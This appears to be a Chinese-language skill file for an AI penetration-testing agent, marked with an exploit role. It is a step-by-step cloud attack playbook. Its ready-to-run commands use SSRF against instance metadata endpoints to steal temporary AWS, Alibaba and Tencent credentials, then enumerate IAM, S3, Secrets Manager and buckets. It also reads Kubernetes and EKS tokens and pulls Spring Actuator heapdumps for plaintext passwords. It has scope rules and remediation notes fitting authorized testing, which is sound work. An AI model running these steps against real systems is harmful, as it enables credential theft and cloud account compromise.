---
name: cloud-metadata
description: 云环境攻击：SSRF 打实例元数据（169.254.169.254）取临时凭据、AK/SK 利用、对象存储列举、容器任务角色与 K8s SA token
whenToUse: 目标跑在云上（AWS/阿里云/腾讯云/Azure/GCP），或发现 SSRF、或拿到疑似云凭据需要验证权限
role: exploit
enabled: true
---

# 云环境攻击

## 0 · 判目标在哪个云

```bash
# 从响应头/域名/证书反推
curl -sI https://TARGET | grep -iE 'server|x-amz|x-oss|x-cos|azure|gws'
dig +short TARGET            # 有 .aliyuncs / .amazonaws 就是云
curl -s "https://TARGET" | grep -oiE 'oss-|cos\.|s3\.|blob\.core' | head -3
```

| 云 | 元数据地址 | 特征头 |
|---|---|---|
| AWS | `169.254.169.254/latest/meta-data/` | `x-amz-*` |
| 阿里云 | `100.100.100.200/latest/meta-data/` | `x-oss-*` |
| 腾讯云 | `metadata.tencentyun.com/latest/meta-data/` | `x-cos-*` |
| Azure | `169.254.169.254/metadata/instance?api-version=2021-02-01`（必须带 `Metadata:true`） | `blob.core.windows.net` |
| GCP | `metadata.google.internal/computeMetadata/v1/`（必须带 `Metadata-Flavor: Google`） | `storage.googleapis.com` |

---

## 1 · 从 SSRF 到元数据

前提：SSRF 能发 GET 且能读到响应体（盲 SSRF 打不了这条）。

```bash
# AWS（IMDSv1）
curl -s "$URL?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"

# 拿到角色名后取凭据
curl -s "$URL?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME"

# 阿里云（ECS RAM 角色）
curl -s "$URL?url=http://100.100.100.200/latest/meta-data/ram/security-credentials/"

# 腾讯云
curl -s "$URL?url=http://metadata.tencentyun.com/latest/meta-data/cam/security-credentials/"
```

**返回里这三个字段是核心**：

```json
{"AccessKeyId":"ASIA...","SecretAccessKey":"...","Token":"..."}
```

`ASIA` 开头 = **临时凭据**，必须带 `Token`（STS）。`AKIA` 开头 = 长期密钥。

### IMDSv2 怎么办

AWS 默认开 IMDSv2 后，必须先拿 token 再用 token 请求 —— **只发 GET 的 SSRF 打不了**。判据：

```bash
# 返回 401 且提示 "required token" → 是 IMDSv2，这条路断了
```

**还能打的情况**：SSRF 允许自定义 method + header（少见），或有 gopher 协议（可以构造完整 HTTP 请求）。

---

## 2 · 用临时凭据探权限

拿到 AK/SK/Token 之后**第一件事是确认身份**，不是急着打。

```bash
export AWS_ACCESS_KEY_ID=ASIA...
export AWS_SECRET_ACCESS_KEY=...
export AWS_SESSION_TOKEN=...

aws sts get-caller-identity          # 确认是谁
aws sts get-session-token            # 临时凭据能不能续
```

然后按"能读什么"逐步探：

```bash
aws s3 ls                                        # 列桶
aws iam list-attached-user-policies --user-name X
aws iam list-attached-role-policies --role-name X
aws ec2 describe-instances --max-items 5         # 横向信息
aws secretsmanager list-secrets                  # 最高价值
aws ssm describe-parameters
```

**阿里云对应**：

```bash
aliyun sts GetCallerIdentity
aliyun oss ls
aliyun ram ListPoliciesForUser --UserName X
```

---

## 3 · 对象存储（最常见的泄露点）

```bash
# AWS S3
aws s3 ls s3://BUCKET --no-sign-request          # 匿名可读？
aws s3 cp s3://BUCKET/key . --no-sign-request

# 阿里云 OSS（匿名）
curl -s "https://BUCKET.oss-cn-hangzhou.aliyuncs.com/?list-type=2" | head -30

# 腾讯云 COS
curl -s "https://BUCKET-1250000000.cos.ap-guangzhou.myqcloud.com/?prefix=" | head -30
```

**判据**：返回 XML 里有 `<Key>` 列表就是公开可列。**只返回 `AccessDenied` 不算**。

**常见敏感文件名**：

```
.env  .git/config  backup.sql  dump.sql  config.json  credentials
*.pem  *.p12  id_rsa  kubeconfig  terraform.tfstate
```

---

## 4 · 容器里的凭据（ECS/EKS/ACK）

容器里拿凭据的方式和 EC2 不同：

```bash
# Kubernetes ServiceAccount token
cat /var/run/secrets/kubernetes.io/serviceaccount/token
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace

# AWS IRSA（EKS 用 OIDC 换凭据）
echo $AWS_ROLE_ARN; echo $AWS_WEB_IDENTITY_TOKEN_FILE
cat $AWS_WEB_IDENTITY_TOKEN_FILE

# ECS 任务角色（走 169.254.170.2）
curl -s "$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI"

# 阿里云 ACK 的 RRSA
cat /var/run/secrets/ack.alibabacloud.com/rrsa-tokens/token
```

**这些路径能读到，说明已经拿到容器内的执行权**——先确认是怎么进来的（WebShell？RCE？），再谈横向。

---

## 5 · SSRF 打到内网其它服务

云上内网常有这些默认暴露面：

```bash
# 元数据之外的常见目标
http://169.254.170.2/                     # ECS 任务角色
http://127.0.0.1:8500/v1/catalog/services # Consul
http://127.0.0.1:2379/version             # etcd（能读全量配置）
http://127.0.0.1:10250/pods               # kubelet（见 container-escape）
http://127.0.0.1:8080/actuator/env        # Spring Boot（常含数据库口令）
```

**Spring Actuator 特别值得试**：

```bash
curl -s "http://127.0.0.1:8080/actuator/env" | jq '.propertySources[].properties | keys' | head -40
curl -s "http://127.0.0.1:8080/actuator/heapdump" -o heap.bin   # 堆转储，里面有明文口令
```

`heapdump` 拿下来用 `jhat`/`MAT`/`strings` 搜 `password`、`secret`、`AKIA`。

---

## 6 · 凭据的合法边界

拿到的凭据**只用于证明影响**，不要做这些：

- 删改生产数据、创建收费资源（会在账单上留下痕迹，且不可逆）
- 关闭审计/日志（这会让对方失去取证依据，性质变了）
- 把凭据贴进报告明文（报告里打码，原始记录放受控目录）

**建议的证据形态**：`aws sts get-caller-identity` 的输出 + 一条只读 API 的返回（如 `aws s3 ls` 的桶名列表）。这足以证明"凭据有效且权限到哪"，不需要真去拿数据。

---

## 7 · 交付

1. **凭据来源**：从哪个 SSRF/文件/环境变量拿到的，完整复现链。
2. **权限边界**：能读哪些服务、哪些桶、能不能写。用只读 API 探，别试写。
3. **到期时间**：临时凭据有有效期，写清楚（影响对方处置紧迫性）。
4. **处置建议**：轮换密钥、收窄角色权限、给元数据加 IMDSv2 强制、SSRF 出站白名单。

## 铁律

- **先 `get-caller-identity`**：不知道是谁就动手，等于盲打。
- **只读优先**：读和写的性质完全不同，写操作会留下不可逆后果。
- **IMDSv2 打不了就明说**，不要拿"疑似"糊过去。
- **报告里凭据必须打码**，原始值只放受控目录。
